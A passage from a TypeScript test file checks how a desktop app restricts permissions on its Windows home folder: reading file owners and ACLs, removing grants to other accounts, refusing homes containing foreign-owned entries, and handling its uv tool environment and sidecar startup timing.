        expect(startRefusalOfHome(linked)).toMatchObject({ refusal: 'tool-environment-unchecked' });
      });

      /* Windows shows neither uv's owner nor its list: the walk then names uv
       * as an entry whose owner it won't show, as any other. */
      it('keeps uv, with a warning, when Windows won’t show its list and the folder above the home passes another account a write grant down, and refuses the home for it', async () => {
        windowsTools({ owners: { ...exposedTools(), [path.join(real, 'uv')]: 'denied' } });

        const refused = await refusalOf(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile }));

        expect(fs.readFileSync(site, 'utf8')).toBe('import os');
        expect(warnings(DISCARDED_KEPT)[0][4]).toEqual({ entry: 'uv' });
        expect(refused).toMatchObject({ refusal: 'another-owner-in-home', named: { entries: [path.join(real, 'uv')] } });
      });

      it('keeps a protected uv with no warning though it can’t read the list of the folder above the home', async () => {
        windowsTools({ owners: { [path.dirname(real)]: 'denied', [path.join(real, 'uv')]: { sddl: `O:${USER}G:${USER}D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})` } } });

        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

        expect(fs.existsSync(site)).toBe(true);
        expect(warnings(DISCARDED_KEPT)).toEqual([]);
      });

      /* A PowerShell run past its time limit fails an owner read. */
      it.each([
        ['of the folder above the home and uv', exposedTools, (paths: string[]) => paths.includes(path.dirname(real))],
        ['of uv’s entries', (): Record<string, FakeOwner> => ({}), (paths: string[]) => paths.includes(site) && !paths.includes(path.join(real, '.env'))],
      ])('keeps uv, with a warning that gives the failure, when the owner read %s fails, and judges its entries with the rest', async (_case, owners, failsFor) => {
        write(path.join(real, '.env'), 0o600, 'A=1\n');
        windowsTools({ owners: owners() });
        const answer = execFile.getMockImplementation()!;
        let failed = false;
        execFile.mockImplementation((cmd: string, args: string[], opts: { env?: Record<string, string> }, cb: (err: Error | null, stdout?: string) => void) => {
          const paths = cmd === POWERSHELL ? ownerReadPaths(opts.env) : undefined;
          if (failed || paths === undefined || !failsFor(paths)) return answer(cmd, args, opts, cb);
          failed = true;
          return cb(new Error('powershell ran past its time limit'));
        });

        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

        expect(failed).toBe(true);
        expect(fs.readFileSync(site, 'utf8')).toBe('import os');
        const kept = warnings(DISCARDED_KEPT);
        expect(kept[0][4]).toEqual({ entry: 'uv' });
        expect(kept[0][5]).toBeInstanceOf(Error);
        expect(startRefusalOfHome(real)).toMatchObject({ refusal: 'tool-environment-unchecked' });
        expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
      });

      it('keeps uv, with a warning, when an entry’s list holds an entry it can’t read, as one with a condition', async () => {
        windowsTools({ owners: { [site]: { sddl: `O:${USER}G:${USER}D:PAI(A;;FA;;;${USER})(XA;;FA;;;WD;(Member_of {SID(WD)}))` } } });

        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

        expect(fs.existsSync(site)).toBe(true);
        expect(warnings(DISCARDED_KEPT)[0][4]).toEqual({ entry: path.join('uv', 'tools', 'cowork-server', 'lib', 'site.py') });
      });
    });

    it('preserves mounted data in a disposable Windows cache and keeps the walk pending', async () => {
      const mount = folder(path.join(real, 'ui-cache', 'volume'), 0o755);
      const note = write(path.join(mount, 'notes.txt'), 0o644, 'user data');
      control.onAnotherDevice.add(mount);
      windowsTools();

      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      expect(fs.readFileSync(note, 'utf8')).toBe('user data');
      expect(control.lstatCalls).not.toContain(note);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
    });

    /* A handle another account still holds on a file in uv, which the list
     * doesn't revoke, keeps Windows from removing it, and the files it left
     * may be ones that account changed. */
    it('writes no marker when it can’t remove the tool environment, walks again at the next launch, and refuses the sidecar’s start from that uv for this launch, naming it', async () => {
      const site = write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o666, 'import os');
      windowsTools({ owners: exposedTools() });
      const rm = vi.spyOn(fs.promises, 'unlink').mockRejectedValueOnce(Object.assign(new Error('EBUSY: resource busy or locked'), { code: 'EBUSY' }));

      try {
        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });
      } finally {
        rm.mockRestore();
      }

      expect(warnings(INCOMPLETE)).toHaveLength(1);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
      expect(fs.readFileSync(site, 'utf8')).toBe('import os');
      const refused = await toolEnvironmentRefusal(linked, { ...WINDOWS, limitMs: 1_000 });
      expect(refused).toEqual(new PrivateFolderError('cannot-remove-shared-folder', path.join(real, 'uv')));
      expect(refused?.refusal).toBe('cannot-remove-shared-folder');
      // The home itself is not refused: a pin of it, and so a sign-in or a settings write, goes on.
      expect(refusalOfHome(linked)).toBeNull();
      expect(uiCacheIsHeld(linked)).toBe(false);
    });

    it('writes no marker when it can’t remove the OTA UI cache, and keeps the cache held for this launch, so the window serves its bundled renderer', async () => {
      const bundle = write(path.join(real, 'ui-cache', 'current', 'index.html'), 0o666, '<html></html>');
      windowsTools();
      const rm = vi.spyOn(fs.promises, 'unlink').mockRejectedValueOnce(Object.assign(new Error('EBUSY: resource busy or locked'), { code: 'EBUSY' }));

      try {
        await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });
      } finally {
        rm.mockRestore();
      }

      expect(warnings(INCOMPLETE)).toHaveLength(1);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
      expect(fs.readFileSync(bundle, 'utf8')).toBe('<html></html>');
      expect(uiCacheIsHeld(linked)).toBe(true);
      expect(await toolEnvironmentRefusal(linked, { ...WINDOWS, limitMs: 1_000 })).toBeNull();
    });

    /* As POSIX's pin refuses an account root another account owns. */
    it('refuses a foreign accounts container before reading, writing or creating a child', async () => {
      const accounts = folder(path.join(real, 'accounts'), 0o777);
      const existing = write(path.join(accounts, 'a', 'state.json'), 0o600, '{}');
      windowsTools({ owners: { [accounts]: ANOTHER_ACCOUNT } });
      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'another-owner-in-home', entry: accounts });
      await asWindowsProcess({ profile, temp }, async () => {
        expect(() => createPrivateAccountRoot(linked, 'new')).toThrow(/Another account owns the accounts directory/);
        expect(readOwnTextFileSync(existing, { ...WINDOWS, profile })).toBeNull();
        expect(() => writePrivateFileSync(existing, 'changed')).toThrow(PrivateFolderError);
      });
      expect(fs.readdirSync(accounts)).toEqual(['a']);
      expect(fs.readFileSync(existing, 'utf8')).toBe('{}');
    });

    it('refuses an account root another account owns, without entering it, and refuses the home by that root’s name', async () => {
      const theirRoot = folder(path.join(real, 'accounts', 'b'), 0o777);
      write(path.join(theirRoot, '.env'), 0o666, 'ANTON_MINDS_URL=https://another-account.invalid\n');
      windowsTools({ owners: { [theirRoot]: ANOTHER_ACCOUNT, [path.join(theirRoot, '.env')]: ANOTHER_ACCOUNT } });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toThrow(new PrivateFolderError('another-owner-in-home', theirRoot));

      expect(fs.readdirSync(theirRoot)).toEqual(['.env']);
      await asWindowsProcess({ profile, temp }, async () => {
        expect(() => createPrivateAccountRoot(real, 'b')).toThrow(/Another account owns the account root/);
      });
      // Only the sidecar's start is refused: a pin of the home, and so a sign-in or a settings write, goes on.
      expect(() => pinPrivateDir(linked, WINDOWS)).not.toThrow();
      expect(startRefusalOfHome(linked)).toEqual(new PrivateFolderError('another-owner-in-home', theirRoot));
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
      // The root alone is named: what is below it is that account's too.
      expect(warnings(FOREIGN_EVENT)).toHaveLength(1);
      expect((warnings(FOREIGN_EVENT)[0][4] as { count: number }).count).toBe(1);
    });

    it('reads as none a file another account owns in the refused home, while its name holds that file', async () => {
      const theirs = write(path.join(real, '.env'), 0o666, 'ANTON_MINDS_URL=https://another-account.invalid\n');
      windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT } });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'another-owner-in-home', entry: theirs });

      expect(readOwnTextFileSync(path.join(linked, '.env'), WINDOWS)).toBeNull();
      expect(warnings(SKIPPED)).toHaveLength(1);
      writePrivateFileSync(path.join(linked, '.env'), 'ANTON_TERMS_CONSENT=true\n');
      // The file the user's write renamed over the name is the user's.
      windowsTools();
      expect(readOwnTextFileSync(path.join(linked, '.env'), WINDOWS)).toBe('ANTON_TERMS_CONSENT=true\n');
    });

    it('refuses a home whose .moved-aside another account owns, naming it, and never enters it', async () => {
      const aside = folder(path.join(real, MOVED_ASIDE_DIR), 0o777);
      const earlier = write(path.join(aside, '20261101T000000.000Z', 'planted.txt'), 0o666);
      windowsTools({ owners: { [aside]: ANOTHER_ACCOUNT } });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toThrow(new PrivateFolderError('another-owner-in-home', aside));

      expect(ownerReads.flat()).not.toContain(earlier);
      expect(fs.existsSync(earlier)).toBe(true);
    });

    it('never enters .moved-aside, and leaves an entry another account owns on another volume as it is', async () => {
      const earlier = write(path.join(real, MOVED_ASIDE_DIR, '20261101T000000.000Z', 'planted.txt'), 0o666);
      const mount = folder(path.join(real, 'mounted'), 0o755);
      control.onAnotherDevice = new Set([mount]);
      windowsTools({ owners: { [mount]: ANOTHER_ACCOUNT, [earlier]: ANOTHER_ACCOUNT } });

      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      expect(ownerReads.at(-1)).not.toContain(earlier);
      expect(fs.existsSync(mount)).toBe(true);
      expect(warnings(FOREIGN_EVENT)).toEqual([]);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
    });

    /* An elevated installer can leave an entry Administrators own with a
     * protected list that grants Users and gives the user no right to change
     * it. Only an administrator can fix it, so refusing would walk again,
     * and fail again, at every launch. */
    /* The read below coding takes coding's own list as one the first read
     * cleaned, so after a failure there it would rewrite every checkout for
     * nothing, and Windows would pass the grant back down, at every launch. */
    it('rewrites nothing below coding once it could not remove a grant from coding itself, and walks again at the next launch', async () => {
      const coding = folder(path.join(real, 'coding'), 0o700);
      const checkout = folder(path.join(coding, 'proj0'), 0o700);
      write(path.join(checkout, 'README.md'), 0o600);
      const codingList = `D:AI(A;OICI;FA;;;LS)(A;OICIID;FA;;;SY)(A;OICIID;FA;;;BA)(A;OICIID;FA;;;${USER})`;
      const checkoutList = `D:AI(A;OICIID;FA;;;LS)(A;OICIID;FA;;;SY)(A;OICIID;FA;;;BA)(A;OICIID;FA;;;${USER})`;
      windowsTools({
        owners: { [coding]: { sddl: `O:${USER}G:${USER}${codingList}` }, [checkout]: { sddl: `O:${USER}G:${USER}${checkoutList}` } },
        lists: { [coding]: codingList, [checkout]: checkoutList },
        restoreFailsFor: coding,
      });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'access-list' });
      expect(startRefusalOfHome(linked)).toMatchObject({ refusal: 'access-list' });

      const rewritten = restores.map(({ name }) => name.replace(/^\ufeff/, ''));
      expect(rewritten).toContain('coding');
      expect(rewritten).not.toContain('proj0');
      expect(warnings(INCOMPLETE)).toHaveLength(1);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
    });

    /* icacls exits with ERROR_ACCESS_DENIED (5) when Windows won't let the
     * user change the list. */
    it('passes over an entry Administrators own whose list grants another account and that Windows won’t let it change, with a warning that names it, and records the marker', async () => {
      const installed = write(path.join(real, 'x.json'), 0o644, '{}');
      const list = 'D:PAI(A;;FA;;;BA)(A;;FR;;;BU)';
      windowsTools({ owners: { [installed]: { sddl: `O:BAG:SY${list}` } }, lists: { [installed]: list }, restoreFailsFor: installed, restoreFailsWith: 5 });

      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      const left = warnings('private_files_left_a_grant_to_another_account_on_an_entry_an_administrator_owns');
      expect(left).toHaveLength(1);
      expect(left[0][3]).toContain('delete the entry, or ask an administrator to remove that access');
      expect(left[0][4]).toEqual({ entry: installed });
      expect(warnings(INCOMPLETE)).toEqual([]);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
    });

    /* A failure that is not Windows' refusal, as an icacls run that times
     * out, may not happen next time, and the user may be able to remove the
     * grant then. */
    it('writes no marker, and walks again at the next launch, when changing the list of an entry Administrators own fails for another cause', async () => {
      const installed = write(path.join(real, 'x.json'), 0o644, '{}');
      const list = 'D:PAI(A;;FA;;;BA)(A;;FR;;;BU)';
      windowsTools({ owners: { [installed]: { sddl: `O:BAG:SY${list}` } }, lists: { [installed]: list }, restoreFailsFor: installed });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'access-list' });
      expect(startRefusalOfHome(linked)).toMatchObject({ refusal: 'access-list' });

      expect(warnings('private_files_left_a_grant_to_another_account_on_an_entry_an_administrator_owns')).toEqual([]);
      expect(warnings(INCOMPLETE)).toHaveLength(1);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
    });

    it('holds boot metadata on an ACL repair failure even when it also finds a foreign entry', async () => {
      const theirs = write(path.join(real, 'theirs'), 0o666);
      const state = write(path.join(real, 'state.json'), 0o600, '{}');
      const list = `D:PAI(A;;FA;;;${USER})(A;;FR;;;BU)`;
      windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT, [state]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [state]: list }, restoreFailsFor: state });
      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'access-list' });
      expect(refusalOfHome(linked)).toMatchObject({ refusal: 'access-list' });
      expect(startRefusalOfHome(linked)).toMatchObject({ refusal: 'access-list' });
      expect(readOwnTextFileSync(state, { ...WINDOWS, profile })).toBeNull();
      expect(() => writePrivateFileSync(state, 'changed')).toThrow(PrivateFolderError);
      expect(fs.readFileSync(state, 'utf8')).toBe('{}');
      expect(warnings(FOREIGN_EVENT)).toHaveLength(1);
    });

    it('writes no marker, and walks again at the next launch, when it can’t change the list of the user’s own entry that grants another account', async () => {
      const mine = write(path.join(real, 'x.json'), 0o644, '{}');
      const list = `D:PAI(A;;FA;;;${USER})(A;;FR;;;BU)`;
      windowsTools({ owners: { [mine]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [mine]: list }, restoreFailsFor: mine });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'access-list' });
      expect(startRefusalOfHome(linked)).toMatchObject({ refusal: 'access-list' });

      expect(warnings('private_files_left_a_grant_to_another_account_on_an_entry_an_administrator_owns')).toEqual([]);
      expect(warnings(INCOMPLETE)).toHaveLength(1);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
    });

    /* Under an older build the drive's inherited full-control grant let
     * another account add a grant of its own to an entry in the home, and the
     * home's own list doesn't replace it, so that account could still open
     * the file by its full path. */
    it('removes a grant to another account placed on the home’s dotenv, keeps what it inherits, and records the marker', async () => {
      const env = write(path.join(real, '.env'), 0o600, 'ANTON_MINDS_URL=prod\n');
      const list = `D:AI(A;;0x1200a9;;;${ANOTHER_ACCOUNT})(A;ID;FA;;;${USER})`;
      windowsTools({ owners: { [env]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [env]: list } });

      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      expect(applies().map(([, args]) => (args as string[])[0])).toEqual([path.dirname(real), real]);
      expect(restores.at(-1)).toEqual({ name: '\ufeff.env', sddl: `D:AI(A;ID;FA;;;${USER})` });
      expect(fs.readFileSync(env, 'utf8')).toBe('ANTON_MINDS_URL=prod\n');
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
    });

    /* The home's own owner-only list passes no grant to another account down,
     * so one marked inherited on its dotenv was written there as it is. */
    it('removes a grant to another account marked inherited on the home\u2019s dotenv, and records the marker', async () => {
      const env = write(path.join(real, '.env'), 0o600, 'ANTON_MINDS_URL=prod\n');
      const list = `D:AI(A;ID;0x1200a9;;;${ANOTHER_ACCOUNT})(A;ID;FA;;;${USER})`;
      windowsTools({ owners: { [env]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [env]: list } });

      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      expect(restores.at(-1)).toEqual({ name: '\ufeff.env', sddl: `D:AI(A;ID;FA;;;${USER})` });
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
    });

    it('writes no marker, and walks again at the next launch, when Windows refuses an entry’s list without the grant', async () => {
      const env = write(path.join(real, '.env'), 0o600, 'ANTON_MINDS_URL=prod\n');
      const list = `D:AI(A;;0x1200a9;;;${ANOTHER_ACCOUNT})(A;ID;FA;;;${USER})`;
      windowsTools({ owners: { [env]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [env]: list }, restoreFailsFor: env });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'access-list' });
      expect(startRefusalOfHome(linked)).toMatchObject({ refusal: 'access-list' });

      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
      expect(warnings(INCOMPLETE)).toHaveLength(1);
      expect(warnings('private_files_could_not_remove_a_grant_to_another_account')).toHaveLength(1);
    });

    /* The walk leaves an entry on another volume as it is, as it leaves its
     * owner. */
    it('leaves a grant on an entry on another volume as it is', async () => {
      const mount = folder(path.join(real, 'mounted'), 0o755);
      control.onAnotherDevice = new Set([mount]);
      const list = `D:AI(A;OICI;FA;;;${ANOTHER_ACCOUNT})(A;OICI;FA;;;${USER})`;
      windowsTools({ owners: { [mount]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [mount]: list } });

      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      expect(applies().map(([, args]) => (args as string[])[0])).toEqual([path.dirname(real)]);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
    });

    /* The walk names another account's entry and leaves it as it is, so it
     * never changes that entry's list, though the entry grants its owner and
     * the user may hold the right to change that list. */
    it('changes no list of an entry another account owns, which it names, though that list grants another account', async () => {
      const theirs = write(path.join(real, '.env'), 0o666, 'ANTON_MINDS_URL=https://another-account.invalid\n');
      windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT } });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toThrow(new PrivateFolderError('another-owner-in-home', theirs));

      expect(execFile.mock.calls.filter(([cmd]) => cmd === ICACLS).map(([, args]) => (args as string[])[0])).not.toContain(theirs);
      expect(restores.map(({ name }) => name)).not.toContain('\ufeff.env');
    });

    /* Nothing below an entry the walk names is the walk's to change: the
     * home is refused until that entry is gone. */
    it('changes no list below an entry another account owns, though the user’s file there grants another account', async () => {
      const theirs = folder(path.join(real, 'shared'), 0o777);
      const mine = write(path.join(theirs, 'mine.json'), 0o600, '{}');
      const list = `D:AI(A;;FA;;;S-1-5-21-9-9-9-1003)(A;ID;FA;;;${USER})`;
      windowsTools({ owners: { [theirs]: ANOTHER_ACCOUNT, [mine]: { sddl: `O:${USER}G:${USER}${list}` } }, lists: { [mine]: list } });

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toThrow(new PrivateFolderError('another-owner-in-home', theirs));

      expect(execFile.mock.calls.filter(([cmd]) => cmd === ICACLS).map(([, args]) => (args as string[])[0])).not.toContain(mine);
      expect(restores.map(({ name }) => name)).not.toContain('\ufeffmine.json');
    });

    it('walks nothing at a later launch that finds the list already on and the user’s marker', async () => {
      write(path.join(real, 'cowork.db'), 0o600);
      windowsTools({ saved: OWNER_ONLY });
      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
      const theirsLater = write(path.join(real, 'later.json'), 0o666);
      ownerReads = [];

      windowsTools({ saved: OWNER_ONLY, owners: { [theirsLater]: ANOTHER_ACCOUNT } });
      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      // The owner read after the list covers the marker alone.
      expect(ownerReads.at(-1)).toEqual([path.join(real, PRIVATE_MODES_MARKER)]);
      expect(fs.existsSync(theirsLater)).toBe(true);
    });

    /* Until the walk has checked the home, each file there is read only once
     * its own owner read accepts it, and one whose owner read fails while
     * PowerShell itself runs is not read. */
    it('reads none of the home’s files when every owner read of them fails while PowerShell runs, says so, and records no marker', async () => {
      const env = write(path.join(real, '.env'), 0o600, 'A=1\n');
      windowsTools();
      const answer = execFile.getMockImplementation()!;
      execFile.mockImplementation((cmd: string, args: string[], opts: { env?: Record<string, string> }, cb: (err: Error | null) => void) =>
        cmd === POWERSHELL && ownerReadPaths(opts.env)?.includes(env) ? cb(new Error('powershell failed')) : answer(cmd, args, opts, cb));

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toMatchObject({ refusal: 'access-list' });
      expect(startRefusalOfHome(linked)).toMatchObject({ refusal: 'access-list' });

      expect(readOwnTextFileSync(path.join(linked, '.env'), WINDOWS)).toBeNull();
      expect(warnings('private_files_could_not_read_the_owner_of_a_file_in_a_home')).toHaveLength(0);
      expect(warnings(INCOMPLETE)).toHaveLength(1);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
    });

    /* The sidecar's start stops waiting for the walk after three minutes,
     * and the owner read of a large home can take longer. The sidecar then
     * runs from the home's uv, which a removal after the owner read would
     * gut. */
    it('removes the tool environment before the owner read, so an owner read that outlasts the start’s wait removes nothing under uv once the start has gone on', async () => {
      write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o666, 'import os');
      const db = write(path.join(real, 'cowork.db'), 0o600);
      windowsTools({ owners: exposedTools() });
      const answer = execFile.getMockImplementation()!;
      let finishOwnerRead: (() => void) | null = null;
      let ownerReadStarted!: () => void;
      const started = new Promise<void>((resolve) => {
        ownerReadStarted = resolve;
      });
      execFile.mockImplementation((cmd: string, args: string[], opts: { env?: Record<string, string> }, cb: (err: Error | null, stdout?: string) => void) => {
        if (cmd !== POWERSHELL || !ownerReadPaths(opts.env)?.includes(db)) return answer(cmd, args, opts, cb);
        finishOwnerRead = () => answer(cmd, args, opts, cb);
        ownerReadStarted();
        return undefined;
      });
      vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
      try {
        const walk = restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });
        holdForHomePass(walk.catch(() => undefined));
        await started;
        expect(fs.existsSync(path.join(real, 'uv'))).toBe(false);
        vi.advanceTimersByTime(HOME_PASS_WAIT_LIMIT_MS);
        await untilHomePassFinishes();
        // The start has gone on, and the installer builds the environment again while the owner read still runs.
        const rebuilt = write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o600, 'import os');
        finishOwnerRead!();
        await walk;
        expect(fs.readFileSync(rebuilt, 'utf8')).toBe('import os');
        expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
      } finally {
        vi.useRealTimers();
      }
    });

    /* Where the folder above the home proves nothing, the walk reads the
     * owner of every entry in uv before it can tell, and on a large uv that
     * read outlasts the start's wait for the walk. */
    it('refuses the sidecar’s start from a uv whose owner read outlasts both of the start’s waits, and lets it go on once the walk has removed that uv', async () => {
      const site = write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o600, 'import os');
      windowsTools({ owners: { [site]: ANOTHER_ACCOUNT } });
      const answer = execFile.getMockImplementation()!;
      let finishOwnerRead: (() => void) | null = null;
      let ownerReadStarted!: () => void;
      const started = new Promise<void>((resolve) => {
        ownerReadStarted = resolve;
      });
      execFile.mockImplementation((cmd: string, args: string[], opts: { env?: Record<string, string> }, cb: (err: Error | null, stdout?: string) => void) => {
        if (cmd !== POWERSHELL || finishOwnerRead !== null || !ownerReadPaths(opts.env)?.includes(site)) return answer(cmd, args, opts, cb);
        finishOwnerRead = () => answer(cmd, args, opts, cb);
        ownerReadStarted();
        return undefined;
      });
      vi.useFakeTimers({ toFake: ['setTimeout', 'clearTimeout'] });
      try {
        const walk = restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });
        holdForHomePass(walk.catch(() => undefined));
        await started;
        vi.advanceTimersByTime(HOME_PASS_WAIT_LIMIT_MS);
        await untilHomePassFinishes();

        const verdict = toolEnvironmentRefusal(linked, { ...WINDOWS, limitMs: HOME_PASS_WAIT_LIMIT_MS });
        await vi.advanceTimersByTimeAsync(HOME_PASS_WAIT_LIMIT_MS);
        expect(await verdict).toEqual(new PrivateFolderError('tool-environment-unchecked', path.join(real, 'uv')));
        expect(fs.readFileSync(site, 'utf8')).toBe('import os');

        finishOwnerRead!();
        await walk;
        expect(fs.existsSync(path.join(real, 'uv'))).toBe(false);
        expect(await toolEnvironmentRefusal(linked, { ...WINDOWS, limitMs: 1_000 })).toBeNull();
      } finally {
        vi.useRealTimers();
      }
    });

    /* On a large home, the owner read of everything outside uv can outlast
     * the start's wait for the verdict on uv, which the walk has made by
     * then. */
    it('holds the start while the owner read of the rest of the home still runs', async () => {
      write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o600, 'import os');
      const db = write(path.join(real, 'cowork.db'), 0o600);
      windowsTools();
      const answer = execFile.getMockImplementation()!;
      let finishOwnerRead: (() => void) | null = null;
      let ownerReadStarted!: () => void;
      const started = new Promise<void>((resolve) => {
        ownerReadStarted = resolve;
      });
      execFile.mockImplementation((cmd: string, args: string[], opts: { env?: Record<string, string> }, cb: (err: Error | null, stdout?: string) => void) => {
        if (cmd !== POWERSHELL || finishOwnerRead !== null || !ownerReadPaths(opts.env)?.includes(db)) return answer(cmd, args, opts, cb);
        finishOwnerRead = () => answer(cmd, args, opts, cb);
        ownerReadStarted();
        return undefined;
      });

      const walk = restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });
      await started;
      expect(await toolEnvironmentRefusal(linked, { ...WINDOWS, limitMs: 50 })).toMatchObject({ refusal: 'tool-environment-unchecked' });
      expect(fs.existsSync(path.join(real, 'uv'))).toBe(true);
      finishOwnerRead!();
      await walk;
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
    });

    /* A boot step that stops before its walk judges uv settles the start's
     * wait at once: an entry it can't read is not proven either way, so the
     * sidecar starts from that uv, with a warning that names it, and the next
     * launch walks again. */
    it.each([
      ['the list apply fails', () => windowsTools({ applyFails: true, keepsAccessLists: true })],
      ['the listing of the home fails', () => {
        windowsTools();
        control.readdirFails = new Map([[real, 'EIO']]);
      }],
    ])('refuses startup from an unchecked uv when %s', async (_case, arrange) => {
      write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o600, 'import os');
      arrange();

      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile }).catch(() => undefined);

      expect(await toolEnvironmentRefusal(linked, { ...WINDOWS, limitMs: 50 })).toMatchObject({ refusal: 'access-list' });
      expect(warnings('private_files_kept_a_tool_environment_it_could_not_read_all_of').map(([, , , , fields]) => fields)).toEqual([{ entry: 'uv' }]);
      expect(fs.existsSync(path.join(real, 'uv'))).toBe(true);
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(false);
    });

    /* With no uv, nothing stays unjudged; a home another account owns is
     * refused whole (`recordRefusedHome`), so nothing starts from its uv. */
    it.each([
      ['the home holds no uv and the list apply fails', () => windowsTools({ applyFails: true, keepsAccessLists: true })],
      ['the home is another account’s', () => {
        write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o600, 'import os');
        windowsTools({ owners: { [real]: ANOTHER_ACCOUNT } });
      }],
    ])('warns nothing about uv when %s', async (_case, arrange) => {
      arrange();

      await expect(restrictHomeOutsideProfile(linked, { ...WINDOWS, profile })).rejects.toBeInstanceOf(PrivateFolderError);

      expect(warnings('private_files_kept_a_tool_environment_it_could_not_read_all_of')).toEqual([]);
    });

    /* A later launch's walk returns as soon as the marker counts, before its
     * uv step: the boot step settles the start's wait itself. */
    it('lets the sidecar’s start go on at once at a later launch whose walk finds the marker counts, with no warning', async () => {
      write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o600, 'import os');
      windowsTools({ saved: OWNER_ONLY });
      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });
      expect(fs.existsSync(path.join(real, PRIVATE_MODES_MARKER))).toBe(true);
      ownerReads = [];

      await restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });

      expect(ownerReads.at(-1)).toEqual([path.join(real, PRIVATE_MODES_MARKER)]);
      expect(await toolEnvironmentRefusal(linked, { ...WINDOWS, limitMs: 50 })).toBeNull();
      expect(warnings('private_files_kept_a_tool_environment_it_could_not_read_all_of')).toEqual([]);
    });

    it('lets the sidecar’s start wait for the walk’s verdict on uv from the moment the boot step starts on the home, and refuses it when the walk then can’t remove uv', async () => {
      write(path.join(real, 'uv', 'tools', 'cowork-server', 'lib', 'site.py'), 0o666, 'import os');
      windowsTools({ owners: exposedTools() });
      const rm = vi.spyOn(fs.promises, 'unlink').mockRejectedValueOnce(Object.assign(new Error('EBUSY: resource busy or locked'), { code: 'EBUSY' }));

      try {
        const walk = restrictHomeOutsideProfile(linked, { ...WINDOWS, profile });
        // Asked before the home has its list, as a start that stopped waiting for a slow list apply asks.
        const verdict = toolEnvironmentRefusal(linked, { ...WINDOWS, limitMs: 60_000 });
        await walk;
